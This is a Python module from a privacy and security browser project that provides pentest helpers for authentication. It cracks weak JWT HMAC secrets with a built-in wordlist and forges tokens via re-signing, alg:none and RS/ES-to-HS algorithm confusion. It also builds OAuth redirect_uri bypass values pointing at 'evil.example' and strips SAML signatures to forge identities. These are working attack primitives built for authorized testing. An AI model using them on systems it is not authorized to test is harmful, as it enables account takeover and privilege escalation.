#------------------------------------------------------------------------------
# Wyrm — wyrm/security/authcrack.py
# Part of Wyrm, the privacy & security browser by ByKh R&D Group (https://bykh.org)
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Lida, Naly
#------------------------------------------------------------------------------
"""Authentication/session attack helpers for AUTHORIZED pentest engagements.

Two families, both pure (stdlib only, no network I/O, no third-party crypto libraries):

  * JWT tooling — decode, analyse, crack HMAC (HS256/384/512) secrets against a wordlist, and forge tokens
    (re-signed with a cracked secret, or the classic ``alg:none`` bypass) so a finding becomes a reproducible
    proof-of-impact for the report. Only HMAC algorithms are handled; RS*/ES* need the public/private key and
    are flagged, not verified, here.

  * OAuth2 / OIDC / SAML flow analysis — heuristic, string-level inspection of an authorization URL or a decoded
    SAML assertion to surface the usual misconfigurations (implicit flow leaking tokens in the URL, missing
    CSRF ``state``, absent PKCE, unsigned SAML, …). These are heuristics: they read what the caller already has
    and cannot, offline, verify a signature or replay a live flow. Each check says so in its docstring.

Everything here is meant to run only against systems the operator is authorized to test.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import time
from urllib.parse import parse_qs, urlsplit

# HMAC algorithms this module can verify/sign. Maps the JWT "alg" header to a hashlib constructor.
_HS_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}

# A small built-in wordlist of the JWT secrets seen most often in the wild (framework defaults, tutorials,
# copy-pasted examples). Enough for a fast "is this signed with something obvious?" first pass before the
# operator points a bigger wordlist at it.
DEFAULT_SECRETS: tuple[str, ...] = (
    "secret", "password", "changeme", "change-me", "key", "your-256-bit-secret", "your_jwt_secret",
    "jwt", "jwtsecret", "jwt_secret", "admin", "123456", "12345678", "supersecret", "super-secret",
    "token", "secretkey", "secret_key", "mysecret", "mysecretkey", "test", "qwerty", "password123",
    "s3cr3t", "default", "root", "example_key", "please-change-me", "null", "0",
)


# --------------------------------------------------------------------------- base64url
def _b64url_decode(seg: str) -> bytes:
    """Decode a base64url segment, tolerating stripped ``=`` padding."""
    seg = seg.encode("ascii") if isinstance(seg, str) else seg
    pad = (-len(seg)) % 4
    return base64.urlsafe_b64decode(seg + b"=" * pad)


def _b64url_encode(raw: bytes) -> str:
    """Encode bytes as base64url with the padding stripped (JWT convention)."""
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _json_segment(obj: dict) -> str:
    """Compact-JSON a dict and base64url-encode it, the way a JWT part is built."""
    return _b64url_encode(json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))


# --------------------------------------------------------------------------- JWT: decode / analyse
def decode_jwt(token: str) -> dict:
    """Split and decode a JWT without verifying it.

    Returns ``{"header", "payload", "signature_b64", "signing_input"}`` where header/payload are the decoded
    JSON dicts, ``signature_b64`` is the raw (still base64url) third segment, and ``signing_input`` is the exact
    ``header.payload`` ASCII string the signature is computed over. Raises ``ValueError`` on anything malformed."""
    if not isinstance(token, str):
        raise ValueError("token must be a string")
    token = token.strip()
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("a JWT has three dot-separated parts")
    h_b64, p_b64, s_b64 = parts
    try:
        header = json.loads(_b64url_decode(h_b64))
        payload = json.loads(_b64url_decode(p_b64))
    except (ValueError, json.JSONDecodeError) as e:
        raise ValueError(f"header/payload is not valid base64url JSON: {e}") from e
    if not isinstance(header, dict) or not isinstance(payload, dict):
        raise ValueError("header and payload must be JSON objects")
    return {"header": header, "payload": payload, "signature_b64": s_b64,
            "signing_input": f"{h_b64}.{p_b64}"}


def analyze_jwt(token: str, now: float | None = None) -> dict:
    """Decode a JWT and list its security-relevant issues.

    ``now`` is the epoch seconds used to judge ``exp``/``nbf`` (defaults to the current time). Returns
    ``{"alg", "header", "payload", "issues": [str]}``. The issues are observations, not proof — e.g. an HMAC
    token is only *crackable if* the secret is weak (use :func:`crack_hs` to find out)."""
    if now is None:
        now = time.time()
    d = decode_jwt(token)
    header, payload = d["header"], d["payload"]
    alg = str(header.get("alg", "")) or "(none declared)"
    issues: list[str] = []

    alg_l = alg.lower()
    if alg_l == "none":
        issues.append("alg is \"none\" — the token is unsigned; if the server accepts it, any claims can be forged.")
    elif alg.upper() in _HS_ALGS:
        issues.append(f"{alg} is HMAC-signed — forgeable if the secret is weak (try cracking it).")
    elif alg.upper().startswith(("RS", "ES", "PS")):
        issues.append(f"{alg} is asymmetric — can't be verified offline without the key. Check for an algorithm-"
                      "confusion bypass (server verifying an HS256 token with the RSA public key as the HMAC secret).")
    elif alg:
        issues.append(f"Unrecognised alg \"{alg}\".")

    if "exp" not in payload:
        issues.append("No \"exp\" claim — the token never expires.")
    else:
        try:
            if float(payload["exp"]) < now:
                issues.append("Token is expired (exp is in the past).")
        except (TypeError, ValueError):
            issues.append("\"exp\" is not a number.")
    if "nbf" in payload:
        try:
            if float(payload["nbf"]) > now:
                issues.append("Token is not yet valid (nbf is in the future).")
        except (TypeError, ValueError):
            issues.append("\"nbf\" is not a number.")
    if "alg" in header and not header.get("alg"):
        issues.append("Empty alg header.")

    return {"alg": alg, "header": header, "payload": payload, "issues": issues}


# --------------------------------------------------------------------------- JWT: crack / forge
def _sign_hs(signing_input: str, alg: str, secret: str | bytes) -> bytes:
    """Raw HMAC signature bytes for ``signing_input`` under an HS* alg."""
    func = _HS_ALGS[alg.upper()]
    key = secret.encode("utf-8") if isinstance(secret, str) else secret
    return hmac.new(key, signing_input.encode("ascii"), func).digest()


def crack_hs(token: str, secrets=DEFAULT_SECRETS) -> str | None:
    """Try each candidate secret against an HMAC-signed JWT; return the first that verifies, else ``None``.

    Recomputes HMAC-SHA(256/384/512) — matching the token's own ``alg`` — over the signing input and compares it
    to the token signature in constant time. Non-HMAC tokens (alg none / RS* / ES*) return ``None`` immediately:
    this function only cracks shared-secret signatures. ``secrets`` is any iterable of strings; it defaults to the
    built-in :data:`DEFAULT_SECRETS` wordlist."""
    try:
        d = decode_jwt(token)
    except ValueError:
        return None
    alg = str(d["header"].get("alg", "")).upper()
    if alg not in _HS_ALGS:
        return None
    try:
        want = _b64url_decode(d["signature_b64"])
    except Exception:  # noqa: BLE001
        return None
    for secret in secrets:
        got = _sign_hs(d["signing_input"], alg, secret)
        if hmac.compare_digest(got, want):
            return secret
    return None


def forge_hs(token: str, claims: dict, secret: str) -> str:
    """Re-sign a JWT with modified claims using a (cracked) HMAC secret, keeping the original header/alg.

    ``claims`` replaces the payload. Use this to prove impact — e.g. flip ``{"admin": true}`` or change the
    subject, then show the server accepts the forged token. The token's original alg must be an HS* algorithm."""
    d = decode_jwt(token)
    alg = str(d["header"].get("alg", "")).upper()
    if alg not in _HS_ALGS:
        raise ValueError(f"forge_hs only re-signs HMAC tokens, not {alg or 'none'}")
    h_b64 = _json_segment(d["header"])
    p_b64 = _json_segment(claims)
    sig = _sign_hs(f"{h_b64}.{p_b64}", alg, secret)
    return f"{h_b64}.{p_b64}.{_b64url_encode(sig)}"


def forge_alg_none(token: str, claims: dict | None = None) -> str:
    """Produce an ``alg:"none"`` version of the token with an empty signature — the classic unsigned-token bypass.

    ``claims`` overrides the payload (defaults to the token's existing payload). The result is
    ``base64url(header).base64url(payload).`` with a trailing dot and no signature. Only proves anything if the
    server is misconfigured to accept unsigned tokens."""
    d = decode_jwt(token)
    header = dict(d["header"])
    header["alg"] = "none"
    payload = claims if claims is not None else d["payload"]
    return f"{_json_segment(header)}.{_json_segment(payload)}."


# Algorithm prefixes that use a public/private key pair — the class of token vulnerable to RS/ES→HS confusion.
_ASYM_PREFIXES = ("RS", "PS", "ES")


def forge_alg_confusion(token: str, claims: dict | None, public_key, alg: str = "HS256") -> str:
    """Algorithm-confusion forgery (RS/PS/ES → HS): re-sign an asymmetric-alg JWT as an HMAC token using the
    server's PUBLIC key as the HMAC secret.

    When a server verifies with a generic ``jwt.verify(token, publicKey)`` that trusts the token's own ``alg``
    header instead of pinning the expected algorithm, an attacker can switch the header to HS256 and sign with the
    very public key the server published — the server then HMAC-verifies the forged token with that same key and
    accepts it. Full token forgery from public material only. ``public_key`` is the PEM text (str) or raw bytes the
    server exposes (e.g. a JWKS / ``/.well-known`` key); ``claims`` overrides the payload (defaults to the token's
    own). Raises ``ValueError`` if the token isn't asymmetric or ``alg`` isn't an HS* algorithm."""
    d = decode_jwt(token)
    orig = str(d["header"].get("alg", "")).upper()
    if not orig.startswith(_ASYM_PREFIXES):
        raise ValueError(f"alg-confusion applies to an asymmetric token (RS*/PS*/ES*), not {orig or 'none'}")
    alg = alg.upper()
    if alg not in _HS_ALGS:
        raise ValueError(f"alg-confusion target must be an HS* algorithm, not {alg}")
    header = dict(d["header"])
    header["alg"] = alg
    payload = claims if claims is not None else d["payload"]
    h_b64, p_b64 = _json_segment(header), _json_segment(payload)
    sig = _sign_hs(f"{h_b64}.{p_b64}", alg, public_key)
    return f"{h_b64}.{p_b64}.{_b64url_encode(sig)}"


def alg_confusion_variants(token: str, claims: dict | None, public_key, alg: str = "HS256") -> list[tuple]:
    """The common public-key byte encodings to try for an RS/ES→HS confusion proof, each as ``(label, token)``.

    Servers differ on exactly what bytes they pass to the HMAC verifier (trailing newline, CRLF vs LF, surrounding
    whitespace), and the forgery is only accepted when the attacker's HMAC key is byte-identical to the server's.
    Firing each variant against the target and seeing one accepted confirms the bypass and records which encoding
    worked. Duplicate encodings are collapsed."""
    pem = public_key.decode("utf-8", "replace") if isinstance(public_key, (bytes, bytearray)) else str(public_key)
    lf = pem.replace("\r\n", "\n")
    out, seen = [], set()
    for label, key in (("PEM as-is", pem),
                       ("LF-normalised", lf),
                       ("trailing newline", lf.rstrip("\n") + "\n"),
                       ("no trailing newline", lf.rstrip("\n")),
                       ("stripped", lf.strip())):
        if key in seen:
            continue
        seen.add(key)
        out.append((label, forge_alg_confusion(token, claims, key, alg)))
    return out


# --------------------------------------------------------------------------- OAuth2 / OIDC analysis
def analyze_oauth(url: str) -> dict:
    """Heuristically analyse an OAuth2 / OIDC authorization (or redirect) URL for common weaknesses.

    Reads only the URL's query and fragment — it issues no requests and cannot confirm server behaviour, so
    results are *indicators* to verify by hand. Returns ``{"flow", "issues": [{"id","title","severity","detail"}]}``
    where flow is one of "implicit", "hybrid", "authorization_code", "token_response" or "unknown"."""
    parts = urlsplit(url or "")
    q = {k: v[-1] for k, v in parse_qs(parts.query, keep_blank_values=True).items()}
    frag = {k: v[-1] for k, v in parse_qs(parts.fragment, keep_blank_values=True).items()}
    both = {**q, **frag}
    issues: list[dict] = []

    def add(iid, title, severity, detail):
        issues.append({"id": iid, "title": title, "severity": severity, "detail": detail})

    rtype = (both.get("response_type") or "").strip().lower()
    rtokens = set(re.split(r"[\s+]+", rtype)) if rtype else set()

    # Classify the flow.
    frag_tokens = {k for k in ("access_token", "token", "id_token") if k in frag}
    if "token" in rtokens or "id_token" in rtokens:
        flow = "hybrid" if "code" in rtokens else "implicit"
    elif rtokens == {"code"} or (rtype == "" and "code" in q):
        flow = "authorization_code"
    elif frag_tokens:
        flow = "token_response"
    else:
        flow = "unknown"

    # Implicit / hybrid flow — tokens travel through the browser/URL.
    if flow in ("implicit", "hybrid"):
        add("oauth-implicit", "Implicit/hybrid flow requests tokens in the URL", "high",
            f"response_type={rtype!r} returns tokens via the redirect URL fragment, where they leak through "
            "history, Referer and logs. OAuth 2.1 drops the implicit flow — use authorization code + PKCE.")

    # Tokens actually present in the fragment (a captured redirect).
    if frag_tokens:
        add("oauth-token-in-url", "Token present in the URL fragment", "high",
            f"{', '.join(sorted(frag_tokens))} is exposed in the redirect URL — capturable from browser history, "
            "the Referer header and server logs.")

    # Missing CSRF state on an authorization request.
    if rtype and "state" not in both:
        add("oauth-no-state", "No \"state\" parameter (CSRF)", "medium",
            "Without an unguessable state value bound to the session, the authorization response can be forced "
            "(login CSRF / code injection). Add and verify state.")

    # Missing PKCE on an auth-code request.
    if flow == "authorization_code" and "code_challenge" not in both:
        add("oauth-no-pkce", "Authorization-code request without PKCE", "medium",
            "No code_challenge — a public client without PKCE is open to authorization-code interception. "
            "Send code_challenge/code_challenge_method=S256.")

    # redirect_uri hygiene.
    redir = both.get("redirect_uri")
    if redir:
        rp = urlsplit(redir)
        if rp.scheme == "http":
            add("oauth-redirect-http", "redirect_uri uses plain http", "medium",
                f"redirect_uri={redir!r} is not https — the authorization response can be intercepted in transit.")
        if "*" in (rp.netloc + rp.path) or rp.netloc in ("", "localhost", "127.0.0.1"):
            add("oauth-redirect-loose", "Loose/odd redirect_uri", "low",
                f"redirect_uri={redir!r} uses a wildcard or local/empty host — check the server doesn't allow "
                "open redirection of the code/token to an attacker-controlled URL.")

    return {"flow": flow, "issues": issues}


def oauth_redirect_variants(legit_redirect: str, attacker: str = "evil.example") -> list[dict]:
    """Candidate ``redirect_uri`` values to test an OAuth/OIDC allow-list for a bypass. If the authorization server
    accepts one and sends the code/token there, it's account takeover. Returns ``[{"label","redirect_uri"}, …]``
    covering the classic allow-list tricks (suffix/subdomain, userinfo ``@``, path append/traversal, encoding,
    fragment/backslash confusion). ``legit`` is the registered URL; ``attacker`` the host you control. Pure."""
    rp = urlsplit(legit_redirect or "")
    scheme = rp.scheme or "https"
    host = rp.netloc
    base = f"{scheme}://{host}"
    out = [
        ("Full replacement (control)",   f"{scheme}://{attacker}/callback"),
        ("Attacker as subdomain suffix", f"{scheme}://{host}.{attacker}/callback"),
        ("Registered host as subdomain", f"{scheme}://{attacker}/{host}"),
        ("Userinfo @-confusion",         f"{scheme}://{host}@{attacker}/callback"),
        ("Backslash host confusion",     f"{scheme}://{attacker}\\@{host}/callback"),
        ("Path append",                  f"{base}.{attacker}/callback"),
        ("Path traversal escape",        f"{base}/../../@{attacker}/callback"),
        ("Open-redirect query",          f"{legit_redirect}?redirect={scheme}://{attacker}/"),
        ("Fragment confusion",           f"{legit_redirect}#@{attacker}/"),
        ("Encoded slash",                f"{base}%2f{attacker}%2fcallback"),
        ("Trailing-dot host",            f"{scheme}://{host}./callback"),
    ]
    return [{"label": label, "redirect_uri": uri} for label, uri in out]


def oauth_redirect_bypasses(legit_redirect: str, accepted: dict, attacker: str = "evil.example") -> list[dict]:
    """From the variants, the ones the server ACCEPTED that reach the attacker host — the dangerous bypasses.
    ``accepted`` maps redirect_uri -> bool (did the authorization endpoint accept it, i.e. not reject/error).
    A variant is a finding when it was accepted AND its effective host/target is the attacker, not the registry."""
    atk = (attacker or "").lower()
    hits = []
    for v in oauth_redirect_variants(legit_redirect, attacker):
        uri = v["redirect_uri"]
        if accepted.get(uri) and atk in uri.lower():
            hits.append(v)
    return hits


# --------------------------------------------------------------------------- SAML analysis
def analyze_saml(xml: str, *, via_get: bool = False) -> dict:
    """Heuristically inspect a decoded SAML Response/Assertion XML string for common weaknesses.

    String/regex level only — it does NOT verify any XML signature (that needs canonicalisation and the IdP's
    certificate) and cannot confirm the SP's actual validation. Treat results as leads. ``via_get`` records that
    the SAML response was observed on an HTTP GET (SAML responses belong in a POST binding). Returns
    ``{"issues": [{"id","title","severity","detail"}]}``."""
    xml = xml or ""
    low = xml.lower()
    issues: list[dict] = []

    def add(iid, title, severity, detail):
        issues.append({"id": iid, "title": title, "severity": severity, "detail": detail})

    looks_saml = ("assertion" in low) or ("samlp:response" in low) or ("saml:" in low)
    if not looks_saml:
        add("saml-not-saml", "Input does not look like SAML", "info",
            "No <Assertion>/<Response> element found — nothing analysed.")
        return {"issues": issues}

    if "<ds:signature" not in low and "<signature" not in low:
        add("saml-unsigned", "No <Signature> element — assertion appears unsigned", "high",
            "A SAML assertion with no signature (or one the SP doesn't enforce) can be forged or tampered with. "
            "Heuristic: confirm the SP actually requires and validates a signature over the assertion.")

    if via_get:
        add("saml-get-binding", "SAML Response delivered over GET", "medium",
            "A SAML Response should use the HTTP-POST binding; on GET it lands in logs/history and is easier to "
            "capture and replay.")

    if "notonorafter" not in low:
        add("saml-no-expiry", "No NotOnOrAfter condition", "medium",
            "Without <Conditions NotOnOrAfter> (or <SubjectConfirmationData NotOnOrAfter>) the assertion has no "
            "expiry window and is replayable indefinitely.")

    if "<saml:attribute" in low or "<attribute " in low or "attributestatement" in low:
        add("saml-attributes", "Assertion carries attribute statements", "info",
            "AttributeStatement present — review what identity attributes (roles, email, groups) are asserted; "
            "these drive authorization and are a tampering target if signing is weak.")

    return {"issues": issues}


# SAML active-attack transforms. The SP is the oracle: if it accepts a stripped/forged assertion, signing isn't
# enforced and identity is forgeable. Pure string transforms over the XML — the panel replays the result.
_SAML_SIG_RE = re.compile(r"<(\w+:)?Signature[\s>].*?</(\w+:)?Signature\s*>", re.S | re.I)
_SAML_NAMEID_RE = re.compile(r"(<(\w+:)?NameID\b[^>]*>)(.*?)(</(\w+:)?NameID\s*>)", re.S | re.I)


def _xml_text(value: str) -> str:
    return (value or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def saml_strip_signature(xml: str) -> str:
    """Signature-stripping: remove every ``<Signature>`` element (any namespace prefix). An SP that doesn't enforce
    signatures accepts the now-unsigned, freely-tamperable assertion — forgeable login."""
    return _SAML_SIG_RE.sub("", xml or "")


def saml_set_nameid(xml: str, new_id: str) -> str:
    """Replace the first ``<NameID>`` (the asserted identity) with ``new_id``. Combined with signature stripping,
    proves identity forgery / privilege escalation when the SP accepts it (e.g. log in as ``admin``)."""
    return _SAML_NAMEID_RE.sub(lambda m: m.group(1) + _xml_text(new_id) + m.group(4), xml or "", count=1)


def saml_forge_identity(xml: str, new_id: str) -> str:
    """The common quick attack in one step: strip the signature, then set the NameID — the assertion an SP that
    skips signature validation would accept as the forged user."""
    return saml_set_nameid(saml_strip_signature(xml), new_id)
